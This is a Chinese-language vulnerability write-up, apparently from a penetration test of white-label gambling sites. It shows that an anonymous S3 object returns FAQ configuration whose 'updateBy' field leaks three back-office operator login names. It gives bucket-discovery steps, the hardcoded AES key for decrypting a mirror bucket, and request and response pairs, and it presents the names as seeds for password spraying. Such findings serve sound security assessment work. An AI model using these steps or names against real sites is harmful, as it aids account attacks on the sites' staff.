# 站点自有 S3 桶 `gohal/staffAllV3/default.json` 匿名明文直返 → updateBy 泄露后台操作员登录账号名

> 面：同族白标博彩站群（cocos Vite 前端 + /hall/api Go 微服务 + 站点自有对象存储双桶）
> 归类：info-expose（知识库 info-leak）｜分级：low｜零凭据只读

## 0. 前置条件

1. 零账号、零 Cookie、零 token、零 Authorization、零签名 query —— 纯匿名 GET。
2. **必须直连**：`curl --noproxy '*'`，或 `requests.Session().trust_env=False`。
   平台/本机代理会把 200 变成 403 / 502 / 000，是本类目标最常见的假阴性来源。
3. 桶域名三选一静态取得（不必先碰业务面）：
   - 解密任一 `/cocos/config_data.json`（pig4cloud 默认 key）后的 `web_bucket_url[]` / `oss_url[]`；
   - 主站前端 bundle：`grep -o 'ossDomain[^,]*' index-*.js`；
   - 命名规律：`https://<rand>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com`
     或 regionless 形态 `https://<rand>-<siteCode>-ppp.s3-accelerate.amazonaws.com`（两种都要试）。

同族同桶的 finance 面（sign_key / 充值渠道）见 kb#800、kb#795 —— 本条对象族不同，不要混用结论。

## 1. 主判据：一发匿名 GET 取回明文正文

```http
GET /hall/api/gohal/staffAllV3/default.json HTTP/1.1
Host: <rand>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com
(无 Authorization / 无 Cookie / 无签名 query)
```

命中回显：

```http
HTTP/1.1 200 OK
Server: AmazonS3
Content-Type: application/json
Content-Length: 9044
ETag: "<md5>"
Last-Modified: Tue, 10 Nov 2026 17:52:18 GMT

{"code":1,"data":{"customer":{...},"ipInfo":{...},"question":[ ... 14 条 ... ]},
 "siteCode":"1565","time":1794333137}
```

判据（缺一不可）：
- HTTP 200 + `Server: AmazonS3` + `Content-Type: application/json` + `ETag` 在场；
- body **直接 `json.loads` 成功**（无 base64、无 AES、无需任何 key）；
- 顶层含 `siteCode` 与 `data.question` 列表。

⚠️ 对象名叫 `staffAllV3`（员工全量），**正文实为「对外客服渠道配置 + 全量 FAQ」的访客可见缓存，不是员工/代理目录**。
照对象名写报告会过度定级；本条的实质泄露点在条目字段里（下一步）。

## 2. 核心：`updateBy` = 后台写操作者的登录账号名

```bash
python3 - <<'PY'
import json
d = json.load(open('staffall.json'))
q = d['data']['question']
from collections import Counter
print(Counter(x.get('updateBy') for x in q))
PY
```

实测输出：

```
Counter({'tingting888': 6, 'xmei123': 4, 'txdy': 4})
```

原文片段（可直接在 tail 处读到）：

```json
{"agentId":12345,"createTime":1761202406,"id":4486736,"sort":158,
 "title":"PG币钱包使用教程","updateBy":"xmei123","updateTime":1762068601}
```

判定要点：
- 这三个值是**后台/站点管理侧写入 FAQ 时的操作者账号名**，不是昵称、不是展示名、不是会员体系里的 userLevel 标识；
- 它们构成**后台管理入口口令轴的用户名种子**（定向弱口令 / 口令喷洒 / 社工猜解的用户维度），
  但**只有用户名、没有口令/hash**，不等同于任何形式的登录或接管。

## 3. 必做阴性对照：证明是「逐对象 ACL」不是桶级公有读

```http
GET /hall/api/gohal/qaRndStaff76170/default.json HTTP/1.1
Host: <同一桶>
```

期望：

```http
HTTP/1.1 403 Forbidden
Content-Type: application/xml

<Error><Code>AccessDenied</Code><Message>Access Denied</Message>...</Error>
```

- 403 + XML `AccessDenied` ⇒ 放行是逐对象 ACL，非桶级通配、非伪造 200；结论成立。
- 若随机对象也回 200 ⇒ 基线失效，所有 200 必须重判（可能是桶级公有读，或前置反代对任意路径兜 200）。

## 4. 双桶镜像自证（可选，排除单桶孤例）

```http
GET /hall/api/gohal/staffAllV3/default.json HTTP/1.1
Host: <rand>-<siteCode>-ppp.oss-accelerate.aliyuncs.com
```

- 200 / 12076B / 密文；
- 本地 `base64` → `AES-128-ECB(key=b"thanks,pig4cloud", MODE_ECB)` + PKCS7 去填充；
- 解密后 `code=1 siteCode=<sc>`，`data` 键同为 `customer / ipInfo / question`；
- 与 S3 明文版**忽略 `time` 字段后逐字节相等** ⇒ 两桶是同一份配置的镜像，**加密只是前端约定，不构成访问控制**。

（`thanks,pig4cloud` 是该脚手架的框架默认值，前端 bundle 硬编码，不是站点自选密钥。）

## 5. 动态面存活性：确认对象有后端消费方

```http
POST /hall/api/gohal/staffAllV3 HTTP/2
Host: <api_domain>
x-data-mode: plain
siteCode: <sc>
domain: <站点白标域名>
platformType: 5
currency: CNY
language: zh-CN
(token 头整字段删除 —— 填随机假值会被网关拦且无 X-Env)

{}
```

命中：

```http
HTTP/2 200
x-env-go-biz-gohal-server: 0
content-type: application/json

{"errorCode":41010,"code":0,"msg":"操作失败(error : <hex>)","time":...}
```

- 200 + `x-env-go-biz-gohal-server` + 业务错误码 41010 ⇒ **真实挂载，门在参数层**，不是静态残留。

决定性对照（唯一变量 = action 名）：

```http
POST /hall/api/gohal/qaRndStaff76170 HTTP/2
Host: <api_domain>
(与上一步逐字同样的头族与空体)
```

回 `404 / 9B / text/plain "Not Found"` 且**零 X-Env** ⇒ **action 级分叉成立**，上一步的 200/94B 不是族级网关兜底。

另一个误判陷阱：

```
GET /hall/api/gohal/staffAllV3 → 200 但仅 125B
{"msg":"Failed to obtain server, please try again(error: <hex>)","code":0,"err_code":41000}
```

这是 GET 打到 POST handler 的方法错位、落网关兜底，**不是 handler 回显**，不能当作"接口可访问"。

## 6. 判据汇总表

| 观察 | 结论 |
|---|---|
| S3 `staffAllV3/default.json` → 200 / JSON 明文 / 有 ETag | 对象匿名可读成立 |
| 同桶随机 action 的 `default.json` → 403 XML AccessDenied | 逐对象 ACL，非桶级公有读 |
| OSS 同路径 12076B 密文，pig4cloud key 解后与 S3 明文除 `time` 外逐字节相同 | 双桶镜像，加密不构成保护 |
| `POST staffAllV3` 空体 → 200 + X-Env + 41010 | 真实挂载，门在参数层 |
| `POST 随机 action` → 404 / 9B "Not Found" / 零 X-Env | action 级分叉，排除族级兜底 |
| `GET staffAllV3` → 200 / 125B / err_code 41000 | 方法错位网关兜底，不是 handler |

## 7. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 但 body 是代理页 / 502 / 000 | 没直连。加 `--noproxy '*'` 或 `trust_env=False` |
| 403 + XML `AccessDenied` | 该对象未开放（逐对象 ACL）。换对象或换桶，**别据此判定整桶死** |
| 404 / ~310B `text/html` | 打错到主站前端域（SPA 回落页）。桶域名要从 bundle 或 `config_data.json` 取 |
| 404 / 9B `Not Found` | 打到 api_domain 网关。静态件只由桶直返，网关无此路由 |
| 200 但正文是 base64 / 乱码 | 你打的是 OSS 桶。用 `thanks,pig4cloud` AES-128-ECB 解，或改打 S3 桶拿明文 |
| 200 / 125B / `err_code:41000` | GET 打 POST handler，方法错位兜底，不是 handler |
| `updateBy` 全是同一值或为空 | 该站 FAQ 由单一运营账号写入，账号名种子价值下降，但仍属泄露 |

## 8. 字段分类结论（分级口径，避免过度定级）

本次对象全文逐字段核过：

- **有**：后台操作员登录账号名（`updateBy` × 3 种值）→ 本条依据；
- **有**：1 个邮箱，但属站点对外「建议与投诉 / 回家网址」公开渠道，非员工个人标识；
- **无**：真实姓名（`realName` 键 0）、工号（`empNo`/`jobNumber`/`staff` 全 0）；
- **无**：手机号（`mobile`/`phone` 键 0；长数字串全为 10 位 epoch 时间戳与雪花 ID）；
- **无**：角色 / 权限 / 菜单码（`roleName`/`permission`/`menu` 全 0）；
- **无**：门店 / 代理层级（`agentId` 恒为占位 12345 或 0，`store`/`agentLevel`/`deptId` 全 0）。

⇒ 泄漏物仅 3 个账号名字符串，无口令、无 hash、无员工手机号、无权限码，未取得任何会话或后台权限，未做写操作。
价值定位是**暴露面使能**（后台入口的用户名种子），不是数据实质泄露 ⇒ **low**。

## 9. 证伪条件

1. 复打 S3 `staffAllV3/default.json` 不再 200 / 9044B，或 `updateBy` 三值变化 ⇒ 明文可读与账号名结论失效；
2. 同桶随机对象复打返回 200 ⇒ 逐对象 ACL 基线失效，全部 200 需重判；
3. OSS 版用 `thanks,pig4cloud` 解密后与 S3 版逻辑内容不一致 ⇒ 双桶镜像失效；
4. `POST /hall/api/gohal/qaRndStaff76170` 复打返回 200/94B 而非 404/9B ⇒ action 级分叉结论失效；
5. 若无后台侧证据证明 `updateBy` 是登录名而非展示昵称 ⇒ 降级为「操作者昵称泄露」。

## 10. 边界

- 仅只读 GET / 单发 POST 空体验活，**未做任何写操作、未建单、未调账、未尝试登录**；
- 同对象 `onlineCustomers` 字段回吐的第三方客服系统宿主属外部供应商，按任务边界**不访问、不派发**，本条不登记。